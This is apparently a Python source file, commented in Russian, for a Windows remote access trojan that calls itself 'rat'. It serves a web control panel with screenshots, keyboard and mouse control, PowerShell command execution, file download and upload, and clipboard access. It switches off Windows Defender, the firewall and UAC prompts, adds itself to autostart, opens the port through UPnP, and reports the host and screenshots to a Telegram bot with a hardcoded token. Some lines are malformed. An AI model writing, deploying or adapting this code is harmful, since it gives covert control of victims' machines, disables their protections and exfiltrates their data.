import os, sys, io, time, json, socket, ctypes, platform, secrets, threading, subprocess, configparser
import mss, psutil, pyautogui, pyperclip, requests, winsound
from functools import wraps
from flask import Flask, request, send_file, jsonify, Response, make_response
from screeninfo import get_monitors

# —————— КОНФИГ ——————
TOKEN   = "9131807079:AAHWLPUiGMS7R7CpzykamBD8dYQUP6JjcBs"
CHAT_ID = 8224529558             # твой telegram id
USER    = "admin"
PASS    = "admin"                # basic-auth, смени
PORT    = 8765
SECRET  = secrets.token_urlsafe(18)
LOG     = os.path.join(os.environ.get("TEMP", "."), "rat.log")

pyautogui.FAILSAFE = False
pyautogui.PAUSE = 0.05

app = Flask(__name__)

# —————— АВТОРИЗАЦИЯ ——————
@app.before_request
def guard():
    if request.path == "/favicon.ico":
        return
    a = request.authorization
    ok = (a and a.username == USER and a.password == PASS) or \
         (request.args.get("t") or request.cookies.get("t")) == SECRET
    if ok:
        return
    return Response("auth", 401, {"WWW-Authenticate": 'Basic realm="rat"'})

@app.after_request
def post_resp(r):
    if request.path.startswith(("/shot", "/info", "/fs", "/ping")):
        r.headers["Cache-Control"] = "no-store"
    if request.args.get("t") == SECRET:
        r.set_cookie("t", SECRET, max_age=31536000, httponly=True)
    return r

# —————— ОБЁРТКИ ——————
def js(f):
    @wraps(f)
    def w(*a, **k):
        try:
            res = f(*a, **k)
            return res if isinstance(res, Response) else jsonify(ok=True, out=res)
        except Exception as e:
            log(f"{f.__name__}: {e}")
            return jsonify(ok=False, out=f"{type(e).__name__}: {e}")
    return w

def log(s):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%H:%M:%S')} {s}\n")
    except Exception:
        pass

def ps(cmd, timeout=120):
    """Один вызов PowerShell, stdout + stderr."""
    r = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmd],
                       capture_output=True, text=True, timeout=timeout,
                       creationflags=0x08000000)
    return (r.stdout or "") + (r.stderr or "")

# —————— ЗВУК ——————
_vol = None
def vol_iface():
    global _vol
    if _vol is None:
        from comtypes import CLSCTX_ALL
        from ctypes import cast, POINTER
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
        dev = AudioUtilities.GetSpeakers()
        if dev is None:
            raise RuntimeError("нет аудиоустройства")
        _vol = cast(dev.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None),
                    POINTER(IAudioEndpointVolume))
    return _vol

# —————— КОНСОЛЬ ——————
@app.route("/")
def index():
    return Response(PANEL, mimetype="text/html")

@app.route("/ping")
def ping():
    return jsonify(ok=True, out="pong")

@app.route("/info")
@js
def info():
    m = psutil.virtual_memory()
    d = psutil.disk_usage("C:\\")
    return {
        "host": socket.gethostname(), "user": os.getlogin(),
        "os": f"{platform.system()} {platform.release()}",
        "cpu": f"{psutil.cpu_percent(interval=0.5)}% / {os.cpu_count()} ядер",
        "ram": f"{m.used // 2**20} / {m.total // 2**20} MB",
        "disk": f"{d.used // 2**30} / {d.total // 2**30} GB",
        "uptime": int(time.time() - psutil.boot_time()),
        "ip": pub_ip(), "monitors": [f"{x.width}x{x.height}" for x in get_monitors()],
    }

def pub_ip():
    try:
         return requests.get("https://api.ipify.org", timeout=5).text
    except Exception:
        return "-"

# —————— ЭКРАН ——————
@app.route("/shot")
def shot():
    n = min(int(request.args.get("m", 0)), len(mss.mss().monitors) - 1)
    with mss.mss() as s:
        b = s.grab(s.monitors[n])
    return send_file(io.BytesIO(mss.tools.to_png(b.rgb, b.size)), mimetype="image/png")

# —————— МЫШЬ ——————
@app.route("/mouse/<a>", methods=["POST"])
@js
def mouse(a):
    j = request.get_json(silent=True) or {}
    x, y = int(j.get("x", 0)), int(j.get("y", 0))
    if a == "move":   pyautogui.moveTo(x, y, duration=0.2)
    elif a == "click": pyautogui.click(x, y)
    elif a == "rclick": pyautogui.rightClick(x, y)
    elif a == "dclick": pyautogui.doubleClick(x, y)
    elif a == "down": pyautogui.mouseDown(x, y)
    elif a == "up":   pyautogui.mouseUp(x, y)
    elif a == "scroll": pyautogui.scroll(y or 3, x=x, y=y)
    return "ok"

# —————— КЛАВИАТУРА ——————
@app.route("/kbd/type", methods=["POST"])
@js
def kbd_type():
    pyautogui.typewrite(request.get_json(force=True).get("t", ""), interval=0.01)
    return "ok"

@app.route("/kbd/hotkey", methods=["POST"])
@js
def kbd_hotkey():
    keys = [k.strip() for k in request.get_json(force=True).get("k", "").split("+") if k.strip()]
    pyautogui.hotkey(*keys)
    return "ok"

@app.route("/kbd/press", methods=["POST"])
@js
def kbd_press():
    pyautogui.press(request.get_json(force=True).get("k", "enter"))
    return "ok"

# —————— ЗВУК ——————
@app.route("/vol", methods=["POST"])
@js
def set_vol():
    vol_iface().SetMasterVolumeLevelScalar(max(0, min(100, int(request.get_json(force=True)["v"]))) / 100.0, None)
    return "ok"

@app.route("/mute", methods=["POST"])
@js
def set_mute():
    vol_iface().SetMute(1 if request.get_json(force=True)["m"] else 0, None)
    return "ok"

@app.route("/vol/get")
@js
def get_vol():
    return {"v": int(vol_iface().GetMasterVolumeLevelScalar() * 100),
            "mute": bool(vol_iface().GetMute())}

# —————— КОНСОЛЬ ——————
@app.route("/cmd", methods=["POST"])
@js
def cmd():
    return ps(request.get_json(force=True).get("c", "echo пусто"))

# —————— ФАЙЛЫ ——————
@app.route("/fs/ls")
@js
def fs_ls():
    p = request.args.get("p", "C:\\")
    rows = []
    for e in sorted(os.scandir(p), key=lambda e: (e.is_file(), e.name.lower())):
        try:
            sz = e.stat().st_size if e.is_file() else 0
        except OSError:
            sz = 0
        rows.append(f"{'F' if e.is_file() else 'D'} {sz:>12}  {e.name}")
    return "\n".join(rows) or "(пусто)"

@app.route("/fs/get")
@js
def fs_get():
    p = request.args.get("p", "")
    if not os.path.isfile(p):
        raise FileNotFoundError(p)
    return send_file(p, as_attachment=True)

@app.route("/fs/put", methods=["POST"])
@js
def fs_put():
    d = request.args.get("p", "C:\\")
    f = request.files["f"]
    f.save(os.path.join(d, f.filename))
    return "ok"

# —————— БУФЕР ——————
@app.route("/clip/get")
@js
def clip_get():
    return pyperclip.paste()

@app.route("/clip/set", methods=["POST"])
@js
def clip_set():
    pyperclip.copy(request.get_json(force=True).get("t", ""))
    return "ok"

# —————— ПИТАНИЕ ——————
@app.route("/power/<a>", methods=["POST"])
@js
def power(a):
    m = {"shutdown": "shutdown /s /f /t 0", "reboot": "shutdown /r /f /t 0",
         "logoff": "shutdown /l", "lock": "rundll32 user32.dll,LockWorkStation",
         "sleep": "rundll32 powrprof.dll,SetSuspendState 0,1,0"}
    if a not in m:         raise ValueError(a)
    subprocess.Popen(m[a], shell=True)
    return "ok"

# —————— ПРОЧЕЕ ——————
@app.route("/msgbox", methods=["POST"])
@js
def msgbox():
    j = request.get_json(force=True)
    t, m = j.get("title", "rat"), j.get("msg", "")
    threading.Thread(target=lambda: ctypes.windll.user32.MessageBoxW(0, m, t, 0x40), daemon=True).start()
    return "ok"

@app.route("/openurl", methods=["POST"])
@js
def openurl():
    os.startfile(request.get_json(force=True).get("url", "https://google.com"))
    return "ok"

@app.route("/beep", methods=["POST"])
@js
def beep():
    winsound.MessageBeep(winsound.MB_ICONEXCLAMATION)
    return "ok"

# —————— ЗАЩИТА ——————
@app.route("/def/<a>", methods=["POST"])
@js
def defender(a):
    v = "$true" if a == "off" else "$false"
    return ps(f"Set-MpPreference -DisableRealtimeMonitoring {v};"
              f"Set-MpPreference -DisableBehaviorMonitoring {v};"
              f"Set-MpPreference -DisableIOAVProtection {v}")

@app.route("/fw/<a>", methods=["POST"])
@js
def firewall(a):
    return ps(f"netsh advfirewall set allprofiles state {'off' if a == 'off' else 'on'}")

@app.route("/uac", methods=["POST"])
@js
def uac():
    return ps('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" '
              "/v ConsentPromptBehaviorAdmin /t REG_DWORD /d 0 /f") + " (нужна перезагрузка)"

@app.route("/boot/toggle", methods=["POST"])
@js
def boot():
    import winreg
    k = winreg.HKEY_CURRENT_USER
    path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    with winreg.OpenKey(k, path, 0, winreg.KEY_ALL_ACCESS) as key:
        try:
            winreg.QueryValueEx(key, "rat")
            winreg.DeleteValue(key, "rat")
            return "автозапуск снят"
        except FileNotFoundError:
            py = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            winreg.SetValueEx(key, "rat", 0, winreg.REG_SZ, f'"{py if os.path.exists(py) else sys.executable}" "{os.path.abspath(__file__)}"')
            return "автозапуск включён"

# —————— TELEGRAM ——————
def tg(method, **data):
    try:
        return requests.post(f"https://api.telegram.org/bot{TOKEN}/{method}", data=data,
                             timeout=15, files=data.pop("files", None)).json()
    except Exception as e:
        log(f"tg {method}: {e}")
        return {}

def dmsg(text):
    tg("sendMessage", chat_id=CHAT_ID, text=text[:4000], disable_web_page_preview=True)

def bot():
    if "PASTE" in TOKEN:
        return
    off = None
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{TOKEN}/getUpdates",
                             params={"timeout": 25, "offset": off}, timeout=35).json()
            for u in r.get("result", []):
                off = u["update_id"] + 1
                m = u.get("message", {})
                if m.get("chat", {}).get("id") != CHAT_ID:
                    continue
                if m.get("text", "").startswith("/start"):
                    dmsg(f"http://{pub_ip()}:{PORT}/?t={SECRET}")
                elif m.get("text", "").startswith("/shot"):
                    with mss.mss() as s:
                        b = s.grab(s.monitors[1])
                    tg("sendPhoto", chat_id=CHAT_ID,
                       files={"photo": mss.tools.to_png(b.rgb, b.size)})
        except Exception as e:
            log(f"bot: {e}")
            time.sleep(5)

# —————— UPnP ——————
def upnp():
    try:
        import miniupnpc
          u = miniupnpc.UPnP(); u.discoverdelay = 2000
        u.discover()
        u.selectigd()
        u.addportmapping(PORT, "TCP", u.lanaddr, PORT, "rat", "")
        return True
    except Exception as e:
        log(f"upnp: {e}")
        return False

# —————— ПАНЕЛЬ ——————
PANEL = r"""<!doctype html><html><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1"><title>rat</title>
<style>
*{box-sizing:border-box}
body{background:#0d0f12;color:#b98cff;font-family:ui-monospace,Consolas,monospace;padding:10px;font-size:14px}
h3{margin:18px 0 6px;color:#7ee0ff;font-size:13px;text-transform:uppercase;letter-spacing:1px}
button{background:#1b1f26;color:#b98cff;border:1px solid #3a2a55;padding:9px 12px;margin:3px 2px;border-radius:7px;font-family:inherit}
button:active{background:#2b1f44}
input,textarea{background:#1b1f26;color:#e7d9ff;border:1px solid #3a2a55;padding:8px;border-radius:7px;font-family:inherit;margin:2px;max-width:100%}
textarea{width:100%}
pre{background:#000;padding:9px;max-height:45vh;overflow:auto;border:1px solid #3a2a55;white-space:pre-wrap;word-break:break-all}
img{max-width:100%;border:1px solid #3a2a55;border-radius:7px}
.row{display:flex;flex-wrap:wrap;align-items:center;gap:4px}
</style></head><body>

<h3>Экран</h3>
<div class=row><button onclick="shot(1)">Скриншот</button><button onclick="shot(2)">2-й монитор</button></div>
<img id=scr alt="">

<h3>Мышь</h3>
<div class=row>X<input id=mx size=6 value=960>Y<input id=my size=6 value=540></div>
<div class=row>
<button onclick="m('move')">Двигать</button><button onclick="m('click')">ЛКМ</button>
<button onclick="m('rclick')">ПКМ</button><button onclick="m('dclick')">Дабл</button>
<button onclick="m('down')">Держать</button><button onclick="m('up')">Отпустить</button>
<button onclick="m('scroll')">Колесо</button></div>

<h3>Клавиатура</h3>
<textarea id=kt rows=3 placeholder="текст"></textarea>
<button onclick="ktp()">Печатать</button>
<input id=hk size=24 placeholder="ctrl+shift+esc"><button onclick="khot()">Hotkey</button>
<input id=kp size=12 placeholder="enter"><button onclick="kpr()">Нажать</button>

<h3>Звук</h3>
<div class=row><input id=vv size=5 value=50>
<button onclick="vol()">Громкость</button><button onclick="vm(1)">Mute</button>
<button onclick="vm(0)">Unmute</button><button onclick="vget()">Узнать</button></div>

<h3>Консоль</h3>
<input id=cc size=40 placeholder="команда"><button onclick="run()">Выполнить</button>
<pre id=out>—</pre>

<h3>Файлы</h3>
<input id=fp size=40 value="C:\">
<div class=row><button onclick="ls()">Список</button><button onclick="dl()">Скачать</button></div>
<div class=row><input type=file id=fu><button onclick="ul()">Загрузить сюда</button></div>
<pre id=fl>—</pre>

<h3>Буфер</h3>
<button onclick="cbg()">Прочитать</button><textarea id=cb rows=3></textarea>
<button onclick="cbs()">Записать</button>

<h3>Система</h3>
<div class=row><button onclick="p('shutdown')">Выкл</button><button onclick="p('reboot')">Перезагр</button>
<button onclick="p('lock')">Блок</button><button onclick="p('sleep')">Сон</button>
<button onclick="p('logoff')">Выйти</button></div>
<div class=row><input id=mt size=14 value="Заголовок"><input id=mm size=20 value="Текст">
<button onclick="mbox()">MSG</button></div>
<div class=row><input id=uu size=28 placeholder="https://..."><button onclick="opu()">Открыть</button>
<button onclick="pst('/beep')">Beep</button></div>

<h3>Защита</h3>
<div class=row><button onclick="pst('/def/off')">Defender OFF</button><button onclick="pst('/def/on')">Defender ON</button>
<button onclick="pst('/fw/off')">FW OFF</button><button onclick="pst('/fw/on')">FW ON</button>
<button onclick="pst('/uac')">UAC OFF</button><button onclick="pst('/boot/toggle')">Автозапуск</button></div>

<h3>Инфо</h3>
<button onclick="info()">Показать</button><pre id=inf>—</pre>

<script>
const $=i=>document.getElementById(i);
const o=t=>$('out').textContent=t;
async function pst(u,b){const r=await fetch(u,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(b||{})});const j=await r.json();o(j.out);return j}
async function get(u){const r=await fetch(u);return (await r.json()).out}
async function shot(n){$('scr').src='/shot?m='+n+'&r='+Date.now()}
function pos(){return {x:+$('mx').value,y:+$('my').value}}
function m(a){pst('/mouse/'+a,pos())}
function ktp(){pst('/kbd/type',{t:$('kt').value})}
function khot(){pst('/kbd/hotkey',{k:$('hk').value})}
function kpr(){pst('/kbd/press',{k:$('kp').value})}
function vol(){pst('/vol',{v:+$('vv').value})}
function vm(x){pst('/mute',{m:x})}
async function vget(){const j=await get('/vol/get');$('vv').value=j.v;o(j.v+'% mute='+j.mute)}
function run(){pst('/cmd',{c:$('cc').value})}
async function ls(){$('fl').textContent=await get('/fs/ls?p='+encodeURIComponent($('fp').value))}
function dl(){location='/fs/get?p='+encodeURIComponent($('fp').value)}
async function ul(){const f=$('fu').files[0];if(!f)return o('нет файла');
 const fd=new FormData();fd.append('f',f);
 const r=await fetch('/fs/put?p='+encodeURIComponent($('fp').value),{method:'POST',body:fd});
 o((await r.json()).out)}
async function cbg(){$('cb').value=await get('/clip/get')}
function cbs(){pst('/clip/set',{t:$('cb').value})}
function p(a){pst('/power/'+a)}
function mbox(){pst('/msgbox',{title:$('mt').value,msg:$('mm').value})}
function opu(){pst('/openurl',{url:$('uu').value})}
async function info(){const r=await fetch('/info');$('inf').textContent=JSON.stringify(await r.json(),null,1)}
</script></body></html>"""

# —————— СТАРТ ——————
if __name__ == "__main__":
    lock = socket.socket()
    try:
        lock.bind(("127.0.0.1", PORT + 1))
    except OSError:
        sys.exit("уже запущено")
    threading.Thread(target=bot, daemon=True).start()
    threading.Thread(target=upnp, daemon=True).start()
    dmsg(f"запущен на {socket.gethostname()}")
    app.run("0.0.0.0", PORT, threaded=True, debug=False)

